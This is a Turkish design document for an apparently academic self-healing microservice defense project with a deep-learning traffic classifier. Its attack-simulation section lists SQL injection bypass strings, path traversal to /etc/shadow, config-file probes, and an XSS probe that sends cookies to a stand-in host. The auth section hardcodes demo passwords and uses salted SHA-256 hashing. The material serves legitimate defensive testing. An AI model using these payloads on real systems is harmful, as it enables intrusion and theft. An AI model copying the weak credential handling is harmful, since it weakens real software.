# OTONOM SİBER SAVUNMA VE SİSTEM İYİLEŞTİRME PROJESİ
## Detaylı Sistem Mimarisi, Servisler, Derin Öğrenme Motoru ve Trafik Kılavuzu (V2)

> **Not:** Bu belge, hiçbir harici taslağa veya eski varsayıma itibar edilmeden, doğrudan projenin **çalışan kaynak kodları** (`docker-compose.yml`, `gateway/nginx.conf`, `simulation/attacks.py`, `simulation/locustfile.py`, mikroservisler, `agents/ml/*` derin öğrenme paketi ve ajan motoru) satır satır analiz edilerek en güncel haliyle hazırlanmıştır.

---

## 1. BÖLÜM: BÜYÜK RESİM (Kuşbakışı Bakış)

### Projenin Temel Amacı
Bu proje; dışarıdan gelen meşru müşteri trafiği ile çok vektörlü siber saldırıları birbirinden gerçek zamanlı ayırt edebilen, siber saldırı anında saldırgan kaynakları Nginx ağ geçidi seviyesinde dinamik olarak engelleyen ve mikroservis arızalarında (örneğin ödeme kasasının çökmesi durumunda) insan müdahalesine gerek kalmadan **kendi kendini iyileştiren (self-healing)** otonom bir mikroservis siber savunma mimarisidir.

### Sistemin Katmanları
Sistem 4 temel blok üzerine inşa edilmiştir:
1. **Giriş ve Yönlendirme (Nginx Gateway):** Sistemin dış dünyaya açık tek kapısı (Port 80); JSON analitik loglama, dinamik IP engelleme (`blocklist.conf`) ve hız sınırlama (`ratelimit.conf`) mekanizmalarını barındırır.
2. **Uygulama Mikroservisleri:**
   * Kimlik Doğrulama Servisi (`auth-service`)
   * Sipariş Yönetim Servisi (`order-service`)
   * Birincil Ödeme Servisi (`payment-service`) ve Yedek Kasa (`payment-backup`)
3. **Gerçekçi Normal Trafik Simülatörü (`locust-traffic`):** 3 farklı insan kullanıcı personası ve 30 IP havuzu ile sistemi canlı bir e-ticaret mağazası gibi sürekli besleyen müşteri motoru.
4. **Otonom Savunma Sistemi (`defense-agent`):** 
   * **CyberHybridNet Derin Öğrenme Motoru (`agents/ml/`):** 1D-CNN, Çift Yönlü LSTM (BiLSTM) ve Çok Başlıklı Zamansal Öz-Dikkat (Multi-Head Self-Attention) katmanlarından oluşan 24-boyutlu nöral tehdit sınıflandırıcısı.
   * **Denetçi & Guardrail Güvenlik Müfettişi (`verifier.py`):** Kararları allowlist, altyapı bütünlüğü ve meşru izdiham süzgecinden geçiren denetim mekanizması.
   * **Müdahale Planlayıcısı & Uygulayıcı (`responder.py`, `executor.py`):** Nginx kurallarını icra eden ve çöken servisleri otonom yedeğe aktaran infaz birimi.

---

## 2. BÖLÜM: AĞ TOPOLOJİSİ VE PORT İZOLASYONU
*Kaynak Kod: `docker-compose.yml`*

Sistemin konteyner mimarisi incelendiğinde katı bir sıfır-güven (zero-trust) ve port izolasyonu tasarımı görülmektedir:

```
[ İnternet / Dış Dünya ]
           │
           │ Sadece Port 80 Açık
           ▼
  ┌─────────────────┐
  │  nginx-gateway  │ (Port: 80:80)
  └────────┬────────┘
           │
   [ Özel Dahili Ağ: "app-net" (Bridge Driver) ]
           │
           ├───► [auth-service]    (Port: 8000 - Dışa KAPALI)
           ├───► [order-service]   (Port: 8000 - Dışa KAPALI)
           ├───► [payment-service] (Port: 8000 - Dışa KAPALI)
           ├───► [payment-backup]  (Port: 8000 - Dışa KAPALI)
           ├───► [locust-traffic]  (Dahili İstemci)
           └───► [attacker]        (Dahili Test Simülatörü)

  ┌────────────────────────────────────────────────────────┐
  │  defense-agent (Otonom Ajan & API - Port 8000:8000)     │
  │  - /var/run/docker.sock (Konteyner Yönetimi)           │
  │  - nginx_logs Volume (Erişim Logları Okuma)            │
  │  - gateway/conf.d Volume (Dinamik Kural Yazımı)        │
  └────────────────────────────────────────────────────────┘
```

### Kritik Güvenlik Detayları:
1. **Tek Dış Giriş Kapısı (Port 80):** Dış dünyaya yalnızca `gateway` konteynerinin 80 numaralı portu açılmıştır (`ports: - "80:80"`).
2. **Dışarıya Tamamen Kapalı Mikroservisler:** `auth-service`, `order-service`, `payment-service` ve `payment-backup` bloklarında hiçbir `ports` eşlemesi yoktur. Yalnızca Docker'ın dahili `app-net` köprü ağı üzerinden erişilebilirler.
3. **Baypas Edilemez Güvenlik:** Dışarıdaki hiçbir kullanıcı veya saldırgan, Nginx kapısını atlatıp doğrudan ödeme veya sipariş servisine erişemez.
4. **Savunma Ajanı Ayrıcalıkları:** `defense-agent` konteyneri logları okumak için `nginx_logs`, engelleme kurallarını yazmak için `./gateway/conf.d` ve konteynerleri yeniden başlatabilmek için `/var/run/docker.sock` soketine doğrudan bağlıdır.

---

## 3. BÖLÜM: AĞ GEÇİDİ (NGINX GATEWAY)
*Kaynak Kod: `gateway/nginx.conf`*

Nginx, sisteme gelen istekleri karşılayan, yönlendiren ve dinamik kurallarla koruma sağlayan **Ters Vekil Sunucudur (Reverse Proxy)**.

### Kodun İçindeki Hayati Mekanizmalar:
1. **Analitik Loglama Formatı (`json_analytics`):**
   * Nginx, her gelen isteği standart metin yerine yapılandırılmış **JSON formatında** `/var/log/nginx/access.json.log` dosyasına anında yazar:
     ```nginx
     log_format json_analytics escape=json '{'
       '"msec": "$msec", '
       '"remote_addr": "$remote_addr", '
       '"x_forwarded_for": "$http_x_forwarded_for", '
       '"request_method": "$request_method", '
       '"request_uri": "$request_uri", '
       '"status": "$status", '
       '"request_time": "$request_time", '
       '"http_user_agent": "$http_user_agent", '
       '"bytes_sent": "$bytes_sent"'
     '}';
     ```
2. **Dinamik IP Engelleme (`include /etc/nginx/conf.d/blocklist.conf;`):**
   * Nginx yapılandırmasının 65. satırında yer alır.
   * Savunma ajanı saldırgan bir IP tespit ettiğinde bu dosyaya `deny <IP>;` satırı ekler ve Nginx'e hafif bir reload sinyali gönderir. Nginx o IP'den gelen sonraki tüm istekleri milisaniyeler içinde `HTTP 403 Forbidden` ile içeri almadan engeller.
3. **Dinamik Hız Sınırlama (`ratelimit.conf`):**
   * `limit_req_zone $binary_remote_addr zone=ip_limit:10m rate=2r/s;`
   * Şüpheli ancak kesin engelleme yapılmak istenmeyen istemciler için saniyede en fazla 2 istek atabilecekleri özel hız sınırlama alanı tanımlıdır.
4. **IP Sahteciliği Kalkanı (`set_real_ip_from`):**
   * Nginx, yalnızca Docker'ın dahili ağından (`172.16.0.0/12`) gelen `X-Forwarded-For` başlıklarını kabul eder. Dışarıdan enjekte edilen sahte başlıkları eler.
5. **Ters Vekil Yönlendirme:**
   * `/health` ➔ Gateway kendi sağlık durumunu döner (`HTTP 200`).
   * `/auth/` ➔ `http://auth-service:8000`
   * `/orders` ve `/orders/` ➔ `http://order-service:8000`
   * `/payment/` ➔ `http://payment-service:8000`

---

## 4. BÖLÜM: KİMLİK DOĞRULAMA SERVİSİ (AUTH SERVICE)
*Kaynak Kod: `services/auth_service/main.py`*

Kullanıcıların sisteme giriş yaptığı, şifrelerin güvenle doğrulandığı ve JWT oturum biletlerinin dağıtıldığı FastAPI servisidir.

### Kodun Çalışma Detayları:
1. **Şifre Güvenliği (Tuzlama ve SHA-256 Hash):**
   * `hash_password(password)`: Şifrenin başına `SALT = "defense_auth_salt_2026"` eklenerek SHA-256 algoritmasıyla özetlenir.
   * Tanımlı Geçerli Kullanıcılar:
     * `admin`: `secret123`
     * `user1`: `pass456`
     * `yasir`: `project2026`
2. **JWT Token Mekanizması:**
   * Başarılı girişte `create_jwt_token(username)` ile 60 dakika geçerli HS256 imzalı JWT üretilir.
3. **Uç Noktalar:**
   * `GET /health`: Servis sağlık durumu.
   * `POST /login`: Giriş denetimi. Yanlış şifre denemelerinde **`HTTP 401 Unauthorized`** fırlatır (kaba kuvvet saldırılarının telemetriye yansımasını sağlar).
   * `GET /verify`: Kendisine sunulan token'ın imzasını doğrular; geçersizse `HTTP 403 Forbidden` döner.

---

## 5. BÖLÜM: SİPARİŞ SERVİSİ (ORDER SERVICE)
*Kaynak Kod: `services/order_service/main.py`*

Müşterilerin sepetlerini oluşturduğu, ürün incelediği ve sipariş verdiği FastAPI servisidir.

### Kodun Çalışma Detayları:
1. **Geçici Hafıza:** Siparişler `orders_db` listesinde saklanır; `GET /orders` son 50 siparişi döner.
2. **Ödeme Entegrasyonu ve Kilitlenme Koruması (3 Saniye Kuralı):**
   * Sipariş oluştururken (`POST /orders`), Sipariş Servisi Ödeme Servisi'ne gidip tahsilat yapar.
   * `httpx.Client(timeout=3.0)`: Eğer ödeme kasası çöker veya kilitlenirse, sipariş servisi 3 saniyede bağlantıyı keser ve `HTTP 503` döner; sonsuz beklemeye girmez.
3. **Otonom İyileştirme Uç Noktası (`/admin/payment-target`):**
   * Birincil ödeme servisi çöktüğünde savunma ajanı bu uç noktaya `target="backup"` bildirir. Sipariş servisi rotasını anında `BACKUP_PAYMENT_URL` (`http://payment-backup:8000`) olarak günceller ve bunu paylaşılan `/config/payment_target.json` dosyasına kaydeder.
4. **Veri Sızıntısı Test Noktası (`GET /orders/export`):**
   * Casus yazılım veri sızdırma simülasyonları için 150 adet sentetik sipariş kaydı dökümü (~35KB-45KB) sunar.

---

## 6. BÖLÜM: ÖDEME SERVİSLERİ (PAYMENT SERVICE & BACKUP)
*Kaynak Kod: `services/payment_service/main.py`*

Sistemde iki adet ödeme konteyneri çalışır:
* `payment-service`: Birincil kasa (`IS_BACKUP=false`).
* `payment-backup`: Yedek/Warm-Standby kasa (`IS_BACKUP=true`).

### Kodun Çalışma Detayları:
1. **Tahsilat (`POST /pay`):** Gelen tutar ve sipariş için benzersiz `payment_id` üretir.
2. **Kaos ve Arıza Enjeksiyon Mekanizması:**
   * `POST /chaos/fail?enable=true`: Ödeme servisini bozar; her isteğe **`HTTP 500 Internal Server Error`** fırlatır.
   * `POST /chaos/latency?seconds=5.0`: Servise 5 saniyelik yapay gecikme enjekte eder.
   * `POST /chaos/fail?enable=false`: Arızayı sonlandırıp servisi normale döndürür.

---

## 7. BÖLÜM: NORMAL TRAFİK SİMÜLASYONU (LOCUST)
*Kaynak Kod: `simulation/locustfile.py`*

Sistemin zemininde gerçek insan davranışlarını taklit eden yapay müşteri motorudur.
`locust -f locustfile.py --host=http://gateway --headless -u 5 -r 1` komutuyla 5 eşzamanlı sanal müşteri çalışır.

### Gerçekçilik ve Persona Yapısı:
1. **IP Havuzu:** 30 adet meşru müşteri IP'si (`198.51.100.101` - `198.51.100.130`).
2. **Modern Tarayıcı Başlıkları:** Chrome 128, macOS Safari 17.5, iPhone 15 Pro, Android 14 ve Firefox 130 başlıkları rastgele rotasyona girer.
3. **Düşünme Süresi (Dwell Time):** İstekler arasında insan gibi `1.0 - 5.0` saniye beklenir.
4. **3 Farklı Müşteri Personası:**
   * **WindowShopperUser (%70 - `weight=7`):** Vitrin gezer; `/orders` ve `/health` okur, sipariş vermez.
   * **ActiveCustomerUser (%20 - `weight=2`):** Şifresiyle giriş yapar, JWT alır, sepete ürün ekler ve sipariş verir (`POST /orders`).
   * **ImperfectCustomerUser (%10 - `weight=1`):** Gezinirken sitede olmayan eski ürün linklerine tıklar (`/orders/outdated-item-XXX`) ve doğal `HTTP 404` gürültüsü üretir.

---

## 8. BÖLÜM: SİBER SALDIRI VE TEST SENARYOLARI (GERÇEK KOD ANALİZİ)
*Kaynak Kod: `simulation/attacks.py`*

Tüm saldırı fonksiyonları modern ve çok vektörlü tekniklerle donatılmıştır:

### 1. Kaba Kuvvet & SQL Injection Yetki Aşımı (`run_bruteforce`)
* **Hedef:** `POST http://localhost:80/auth/login`
* **Vektörler:** 
  * Gerçek sızıntı veritabanlarından derlenmiş kullanıcı/şifre ikilileri (`admin`, `root`, `support`, `yasir` vb.).
  * **SQL Injection Auth Bypass Payloadları:** `admin' OR '1'='1'--`, `' UNION SELECT 'admin','secret123'--`, `1' OR 1=1--`.
  * Değişken ağ jitter'ı (`0.10s - 0.28s`) ve modern User-Agent rotasyonu.
* **Sonuç:** Nginx Gateway IP'yi `blocklist.conf` ile engellediğinde HTTP 403 yanıtı alınır ve saldırı sonlandırılır.

### 2. Çok Vektörlü Asimetrik L7 DoS (`run_dos`)
* **Hedef:** `http://localhost:80/orders`
* **Vektörler:**
  * **Darbe Dalgaları (Pulsating Wave):** Her 4 saniyenin 3 saniyesinde yoğun darbe, 1 saniyesinde duraklama (`sleep(0.12)`).
  * **Yüksek Entropili Önbellek Atlatma (Cache Buster):** `?_cb=<16_byte_hex>!$<random_num>&hash=<b64>`.
  * **Asimetrik Ağır JSON Flood:** %45 oranında ağır `POST /orders` yükü (500-1500 baytlık açıklamalar ve yüksek işlemci maliyeti).
* **Sonuç:** Nginx saniyede yüzlerce isteği karşılayıp engelledikten sonra IP banlanır.

### 3. Gelişmiş OWASP Zafiyet & Keşif Taraması (`run_scan`)
* **Hedef:** 38 farklı zafiyet ve keşif uç noktası.
* **Vektörler:**
  * **SQL Injection Probları:** `/orders?id=1' UNION SELECT ...`, `/orders?category='OR'a'='a`, `/orders?filter=1;WAITFOR DELAY ...`.
  * **XSS Probları:** `/orders?search=<script>fetch('http://c2.local/steal?c='+document.cookie)</script>`, `javascript:alert(1)`.
  * **Path Traversal / LFI Probları:** `/orders/../../../../etc/passwd`, `/orders/..%2f..%2f..%2fetc%2fshadow`, `/orders/....//....//etc/hosts`.
  * **Hassas Konfigürasyon Fuzzing:** `/.env`, `/.git/config`, `/admin/backup.sql`, `/actuator/env`, `/v2/api-docs`, `/swagger.json`, `/phpmyadmin/index.php`.
* **Sonuç:** Yüksek 404 oranı, yüksek tekil yol oranı ve OWASP imza puanları ile `SCANNING` olarak tespit edilir ve IP engellenir.

### 4. Meşru İndirim İzdihamı (`run_flash_crowd`)
* **Hedef:** `http://localhost:80/orders`
* **Vektör:** 30 farklı sanal müşteri IP'si (`198.51.100.10` - `198.51.100.40`), saniyede onlarca istek, **%100 HTTP 200 OK yanıtı (%0 hata oranı)**.
* **Amaç:** Modelin ve Denetçi'nin yoğun trafiği DoS ile karıştırmayıp `FLASH_CROWD` / `NORMAL` olarak güvenle izlemede bırakmasını (`observe`) test etmek.

### 5. Zararlı Yazılım / Enfekte Cihaz Simülasyonu (`run_malware`)
* **Kaynak IP:** `172.18.0.99`
* **Vektörler:**
  1. **C2 Beaconing (Kalp Atışı):** Her `0.73 - 0.77` saniyede bir `/orders?beacon=heartbeat&session=<high_entropy_b64>` (katı ritmik düzen, `CV < 0.12`).
  2. **Veri Sızdırma (Data Exfiltration):** Her `1.2 - 1.8` saniyede bir `/orders/export` üzerinden 35KB-45KB'lık sipariş veri tabanı dökümü indirme.
  3. **Yanal Keşif (Lateral Movement):** Dahili uç noktaları (`/auth/tokens`, `/payment/keys`, `/internal/admin`) tarama.
* **Sonuç:** Düşük CV ve yüksek veri çekim hacmi ile `MALWARE` olarak tespit edilir; konteyner izole edilir veya Gateway'de banlanır.

### 6. Kaos Enjeksiyonu ve Otonom İyileşme (Self-Healing)
* **Senaryo:** `mode="fail"` ile birincil ödeme servisine 500 hatası verdirilir.
* **İyileşme Refleksi:**
  1. `defense-agent` sağlık kontrolünde birincil servisin çöktüğünü yakalar (`service_health["payment-service"] = False`).
  2. Müdahale Planlayıcısı `ActionProposal(action_type="switch_to_backup")` üretir.
  3. Uygulayıcı Sipariş Servisi'ne `POST /admin/payment-target?target=backup` komutunu gönderir.
  4. Sipariş servisi tüm ödemeleri yedek kasaya (`payment-backup`) aktarır; alışveriş akışı kesintisiz devam eder.
  5. Birincil kasa onarıldığında sistem rotayı sessizce tekrar ana servise çevirir.

---

## 9. BÖLÜM: DERİN ÖĞRENME SAVUNMA MOTORU VE OTONOM AJAN MİMARİSİ (AGENTS & ML)
*Kaynak Kodlar: `agents/ml/*`, `agents/diagnostician.py`, `agents/verifier.py`, `agents/responder.py`, `agents/executor.py`*

Projenin karar mekanizması, geleneksel yavaş ve halüsinasyona açık LLM yapıları yerine; **milisaniyelik çıkarım süresine sahip çok katmanlı Derin Öğrenme Mimarisi (`CyberHybridNet`)** ve açıklanabilirliği sağlayan **4 Aşamalı ReAct Çıkarım Hattı** üzerine kurulmuştur.

```
                  ┌─────────────────────────────────────────────────────────┐
                  │                 Nginx Ham Erişim Logları                │
                  └────────────────────────────┬────────────────────────────┘
                                               │
                                               ▼
                  ┌─────────────────────────────────────────────────────────┐
                  │   agents/ml/features.py (24-Boyutlu Öznitelik Çıkarımı) │
                  │   - Oranlar, Entropi, CV, OWASP İmzaları, Akış Dinamiği │
                  └────────────────────────────┬────────────────────────────┘
                                               │
                                               ▼
                  ┌─────────────────────────────────────────────────────────┐
                  │         CyberHybridNet (agents/ml/model.py)             │
                  │   ┌─────────────────────────────────────────────────┐   │
                  │   │ 1D-CNN (Conv1d 64 Kanal, Kernel 3, ReLU, Norm)  │   │
                  │   └────────────────────────┬────────────────────────┘   │
                  │                            ▼                            │
                  │   ┌─────────────────────────────────────────────────┐   │
                  │   │ BiLSTM (128 Gizli Boyut, 2 Katman, Çift Yönlü)  │   │
                  │   └────────────────────────┬────────────────────────┘   │
                  │                            ▼                            │
                  │   ┌─────────────────────────────────────────────────┐   │
                  │   │ Temporal Self-Attention (4 Başlıklı Öz-Dikkat)  │   │
                  │   └────────────────────────┬────────────────────────┘   │
                  │                            ▼                            │
                  │   ┌─────────────────────────────────────────────────┐   │
                  │   │ MLP Sınıflandırma Kafası (Softmax 6 Tehdit Sınıfı)│   │
                  │   └─────────────────────────────────────────────────┘   │
                  └────────────────────────────┬────────────────────────────┘
                                               │
                                               ▼
                  ┌─────────────────────────────────────────────────────────┐
                  │  DENETÇİ (verifier.py) - Guardrail & Güven Süzgeci      │
                  │  1. check_allowlist (Korumalı Servis Kontrolü)          │
                  │  2. audit_traffic_dispersion (İzdiham Denetimi)         │
                  │  3. evaluate_neural_confidence_gate (Eşik Doğrulama)    │
                  │  4. finalize_verification (APPROVED / VETOED / DOWNGRADE│
                  └────────────────────────────┬────────────────────────────┘
                                               │
                                               ▼
                  ┌─────────────────────────────────────────────────────────┐
                  │  UYGULAYICI (executor.py) - Nginx & Docker İnfaz Motoru │
                  │  - blocklist.conf (deny <IP>; & nginx -s reload)        │
                  │  - Failover (Yedek Kasaya Aktarma / Geri Alma)          │
                  └─────────────────────────────────────────────────────────┘
```

### 1. 24-Boyutlu Öznitelik Çıkarım Motoru (`agents/ml/features.py`)
Her istemci için her zaman adımında 24 kritik matematiksel ve istatistiksel öznitelik çıkarılır:
1. `req_rate`: İstek hızı (req/s).
2. `peak_5s`: 5 saniyelik kayan penceredeki azami istek sayısı.
3. `inter_arrival_mean`: İstekler arası ortalama zaman aralığı (saniye).
4. `inter_arrival_std`: İstek aralığı standart sapması.
5. `cv`: Varyasyon katsayısı (`std / mean`).
6. `beacon_score`: Periyodik C2 beaconing skoru (`1.0 - cv`).
7. `post_ratio`: POST metodu oranı.
8. `status_2xx_ratio`: Başarılı HTTP 2xx yanıt oranı.
9. `status_401_ratio`: HTTP 401 yetki hatası oranı (kaba kuvvet göstergesi).
10. `status_403_ratio`: HTTP 403 engeli oranı.
11. `status_404_ratio`: HTTP 404 bulunamadı oranı (keşif/tarama göstergesi).
12. `status_5xx_ratio`: HTTP 5xx sunucu hatası oranı (DoS göstergesi).
13. `unique_paths_ratio`: Tekil yol oranı.
14. `unique_404_ratio`: Tekil 404 yol oranı.
15. `avg_bytes_sent`: Ortalama yanıt boyutu (bayt).
16. `sens_hits_norm`: Hassas uç noktalara erişim sayısı.
17. `avg_latency`: Ortalama istek işleme gecikmesi.
18. `global_ip_share`: Küresel trafikteki istek payı.
19. `unique_sources_norm`: Küresel tekil istemci sayısı.
20. `uri_entropy_avg`: Ortalama URI Shannon Entropisi.
21. `sqli_score_max`: URL-decode destekli SQL Injection imza yoğunluğu.
22. `xss_score_max`: URL-decode destekli XSS imza yoğunluğu.
23. `traversal_score_max`: Path Traversal / LFI imza yoğunluğu.
24. `special_char_ratio_avg`: URI özel karakter yoğunluğu.

### 2. Derin Öğrenme Model Mimarisi (`CyberHybridNet` - `agents/ml/model.py`)
* **Girdi Boyutu:** `[batch_size, 8 zaman adımı, 24 öznitelik]`
* **1D-CNN Katmanı:** 64 filtreli `Conv1d(24, 64, kernel_size=3, padding=1)`, ardından `BatchNorm1d`, `ReLU` ve `Dropout(0.2)`. Yerel öznitelik kalıplarını yakalar.
* **Çift Yönlü LSTM (BiLSTM):** `hidden_size=128`, 2 katman, `bidirectional=True`, `Dropout(0.2)`. 8 adımlık zamansal sekans üzerindeki ileri ve geri saldırı dinamiklerini modeller (`latent_size = 256`).
* **Çok Başlıklı Zamansal Öz-Dikkat (Temporal Multi-Head Attention):** 4 dikkat başlığı (`num_heads=4`, `embed_dim=256`). 8 zaman adımından hangisinin saldırının tepe noktası olduğunu hesaplar ve dikkat ağırlıklarını üretir.
* **Sınıflandırma Başlığı (MLP):** `Linear(256, 128) -> ReLU -> Dropout(0.3) -> Linear(128, 6) -> Softmax`.
* **6 Çıktı Tehdit Sınıfı:** `NORMAL`, `FLASH_CROWD`, `DOS`, `BRUTEFORCE`, `SCANNING`, `MALWARE`.

### 3. Eğitim Veri Kümesi ve Başarım Metrikleri (`dataset.py`, `train.py`)
* **Veri Kümesi:** Her sınıftan 3,000 sekans olmak üzere toplam **18,000 zamansal sekans**.
* **Gerçekçi Sınır Gürültüsü:** Akademik gerçekçilik için sentetik kusursuzluk tuzağından kaçınılmış; dalga çukurları, unutulan şifre denemeleri, doğal 404 sakar kullanıcı gürültüleri veri kümesine enjekte edilmiştir.
* **Donanım ve Eğitim:** NVIDIA GeForce RTX 4050 Laptop GPU üzerinde eğitilmiştir.
* **Held-out Test Kümesi Başarımı:**
  * **Test Doğruluğu (Accuracy):** **%99.59**
  * **Macro-F1 Skoru:** **%99.60**
  * **NORMAL Sınıfı Kesinliği (Precision):** **%100.00**
  * **Meşru Trafikte Yanlış Alarm Oranı (False Positive Rate):** **%0.00**
  * **Çıkarım Gecikmesi:** CPU/GPU üzerinde **1.5 ms – 25 ms** (eski LLM'lere göre 200 kat daha hızlı).

### 4. 4 Aşamalı ReAct Açıklanabilirlik Hattı (`DiagnosticianAgent`)
Model kapalı bir kara kutu gibi çalışmaz; jüriye ve gösterge paneline her teşhisi için 4 yapılandırılmış ReAct adımı sunar:
* **Adım 1 (`extract_multivariate_features`):** 24-boyutlu telemetri matrisi, Shannon entropisi ve OWASP imza taraması hesaplanır.
* **Adım 2 (`spatial_temporal_encoding`):** Conv1D ve BiLSTM katmanları mekansal ve zamansal sekans durumunu kodlar.
* **Adım 3 (`temporal_self_attention`):** Çok başlıklı öz-dikkat mekanizması en kritik zaman adımını ve dikkat ağırlıklarını (`attention_weights`) belirler.
* **Adım 4 (`neural_classification`):** Softmax olasılık dağılımı (`class_probabilities`) üretilir ve karar eşiği (`0.65`) ile aday eylem belirlenir.

### 5. Denetçi ve Guardrail Müfettişi (`VerifierAgent`)
Derin öğrenme modelinin ürettiği aday kararı bağımsız bir denetim süzgecinden geçirir:
* **Adım 1 (`check_allowlist`):** Hedef IP'nin sistem beyaz listesinde (`ALLOWLIST: gateway, auth, order, payment, locust`) olup olmadığını denetler. İç servisler asla engellenemez.
* **Adım 2 (`audit_traffic_dispersion`):** Tekil IP dağılımını inceleyerek meşru indirim izdihamı (Flash Crowd) durumlarında masum müşterilerin korunmasını garanti eder.
* **Adım 3 (`evaluate_neural_confidence_gate`):** Model güven skorunu eşiklerle kıyaslar (`>= 0.82` tam onay, `0.65 - 0.82` arası cezayı hafifleterek `rate_limit` uygulama, `< 0.65` veto etme).
* **Adım 4 (`finalize_verification`):** Nihai hükmü verir: `APPROVED`, `VETOED` veya `DOWNGRADED`.

---

## 10. BÖLÜM: KRİTİK ALTYAPI VE KARARLILIK MEKANİZMALARI

### 1. Kayan Pencere (Sliding Window) ve Bellek Yönetimi
* `agents/behavior.py` içerisindeki `BehaviorTracker`, son 30 saniyelik (`BEHAVIOR_WINDOW_SECONDS = 30`) kayan pencere tutar.
* `evict()` fonksiyonu 30 saniyeden eski olayları bellekten temizler; bellek sızıntısı veya kümülatif veri şişmesi yaşanmaz.

### 2. Log Kitap Ayracı (`last_pos`)
* Gözlemci ajan log dosyasını her döngüde baştan okumaz; `self.last_pos` bayt imleciyle yalnızca o 3 saniyede yazılmış yeni satırları okur.

### 3. Kırmızı Çizgi Koruması (Hardcoded Safety Net)
* `agents/responder.py` içerisinde:
  `if action_target in ALLOWLIST: approved_by_guardrails = False`
* Model bir iç servisi suçlasa dahi, sistemin kendi kendini kilitlemesi (Self-Harm) kod seviyesinde engellenir.

---

## 11. BÖLÜM: TEKNİK TERİMLER SÖZLÜĞÜ

1. **CyberHybridNet:** 1D-CNN, Çift Yönlü LSTM ve Çok Başlıklı Öz-Dikkat katmanlarını birleştiren hibrit derin öğrenme tehdit sınıflandırıcısı.
2. **1D-CNN (1-Boyutlu Evrişimli Ağ):** Ağ öznitelik vektöründeki yerel imza ve korelasyon kalıplarını süzen evrişim katmanı.
3. **BiLSTM (Çift Yönlü LSTM):** Saldırı adımlarını hem kronolojik hem ters kronolojik bağlamda işleyen hafızalı yapay sinir ağı katmanı.
4. **Temporal Self-Attention (Zamansal Öz-Dikkat):** Saldırının 8 adımlık sekans içerisindeki en kritik anormallik adımına odaklanmasını sağlayan dikkat mekanizması.
5. **Shannon Bilgi Entropisi ($H$):** URL ve parametrelerdeki rastgelelik ve karmaşıklık derecesidir; şifreli C2 beaconing ve fuzzing saldırılarını matematiksel olarak ele verir.
6. **Varyasyon Katsayısı ($CV = \sigma / \mu$):** İstek aralıklarının düzenlilik derecesidir. İnsanlar düzensizdir ($CV > 0.8$), botlar ve virüsler ritmiktir ($CV < 0.15$).
7. **ReAct Döngüsü (Reasoning + Acting):** Modelin adli adımları düşünce, eylem ve gözlem sırasıyla açıklanabilir şekilde sunması.
8. **Guardrail (Güvenlik Korkuluğu):** Derin öğrenme çıktısını altyapı güvenliği ve allowlist kurallarına göre denetleyen koruma bariyeri.
9. **Failover (Otonom Yedeğe Geçiş):** Birincil ödeme servisi çöktüğünde siparişlerin otomatik olarak yedek kasaya yönlendirilmesi.
10. **TTL (Time-To-Live / Karantina Süresi):** Dinamik IP engellerinin geçerlilik süresidir (varsayılan 30 saniye); süre dolunca istemci affedilir.

---

## 12. BÖLÜM: MİMARİ GELİŞTİRMELER VE DERİN ÖĞRENME DÖNÜŞÜMÜ (LLM'DEN HİBRİT DL MİMARİSİNE GEÇİŞ)

Bu bölümde, projenin ilk sürümlerindeki kısıtlar ayıklanmış ve akademik savunmaya tam uygun modern bir yapay zeka omurgası kurulmuştur:

### 1. LLM Halüsinasyonu ve Gecikme Darboğazının Çözümü:
* **Eski Sorun:** Ollama (Llama-3.2) veya Gemini gibi büyük dil modelleri her döngüde 3 ila 15 saniye gecikmeye yol açıyor, deterministik olmayan metin çıktıları üretebiliyor ve ekran kartını aşırı yoruyordu.
* **Uygulanan Çözüm:** 
  * `agents/ml/` modüler paketi geliştirildi.
  * `CyberHybridNet` mimarisi eğitilerek **çıkarım süresi 2-25 milisaniyeye indirildi** (gerçek zamanlı savunma sağlandı).
  * Karar süreci rastlantısal metin üretiminden çıkarılıp Softmax olasılık vektörlerine ve katı eşiklere bağlandı.

### 2. Açıklanabilirliğin Korunması:
* LLM'den vazgeçilirken yapay zekanın "neden bu kararı verdiği" gizlenmedi.
* `DiagnosticianAgent` ve `VerifierAgent`, `CyberHybridNet`'in iç aktivasyonlarını, dikkat ağırlıklarını (`attention_weights`), entropi ve imza ölçümlerini 4 aşamalı yapılandırılmış ReAct kayıtlarına dönüştürerek gösterge paneline eksiksiz yansıtır.

### 3. Çıpalama ve Kural Önyargısının Önlenmesi:
* Analist modeli kural motorunun hazır etiketlerini değil; 24-boyutlu ham telemetri matrisini bağımsız olarak değerlendirir. Teşhis doğrudan sinir ağının kendi ağırlıklarıyla konur.

---

## 13. BÖLÜM: DİJİTAL KONTROL MERKEZİ (DASHBOARD) VE YENİDEN TASARIM MİMARİSİ
*Kaynak Kodlar: `dashboard/src/app/page.tsx`, `dashboard/src/app/TopologyFlow.tsx`*

Kullanıcının ve jürinin sistemi gerçek zamanlı izlediği kurumsal **Siber Güvenlik Operasyon Merkezi (SOC - Security Operations Center)** arayüzüdür (`http://localhost:3000`).

### 1. Arayüz Bileşenleri ve Canlı Göstergeler:
1. **Canlı Ağ Akışı ve Mikroservis Topolojisi (`TopologyFlow.tsx`):**
   * 5 mikroservisin sağlık durumunu, Nginx yönlendirmelerini ve aktif ödeme rotasını (`payment-service` veya `payment-backup`) anlık olarak gösterir.
   * Birincil ödeme çöktüğünde arayüz anında **`⚡ DEVREDE (FAILOVER AKTİF)`** durumuna geçer.
2. **Gerçek Zamanlı Metrik Şeridi:**
   * Anlık İstek Hızı (RPS), Tekil İstemci Sayısı, HTTP Hata Oranları, Aktif Engelli IP Sayısı ve son 60 pencerenin SVG sparkline dalga formu.
   * **Gecikme Paneli:** `DL: X ms` (CyberHybridNet çıkarım süresi) ve `İcra: Y ms` (Nginx kural uygulama süresi).
3. **Jüri Demo Merkezi (Canlı Simülasyon Butonları):**
   * Siber Saldırı Testleri: Dalgalı DoS, Akıllı Brute-Force, OWASP Dizin Keşfi, Meşru İzdiham (Flash Crowd), Enfekte Host (Malware).
   * Kendi Kendini İyileştirme Testleri: `⚠️ Ödemeyi Çökert` ve `🔄 Ödemeyi Kurtar`.
   * Sistem Sıfırlama: `Sistemi Sıfırla (State Reset)`.
4. **Çok Ajanlı Karar ve Denetim Günlüğü (Audit Log):**
   * Her savunma döngüsünün 4 aşamasını (`Gözlemci`, `DL Analist (CNN-BiLSTM-Attn)`, `Denetçi (Guardrail & Güven)`, `Uygulayıcı`) kronolojik olarak listeler.
   * Analistin dikkat odağını, Softmax olasılıklarını, Denetçi'nin allowlist kontrollerini ve Nginx'in milisaniyelik reload sürelerini detaylı olarak görüntüler.
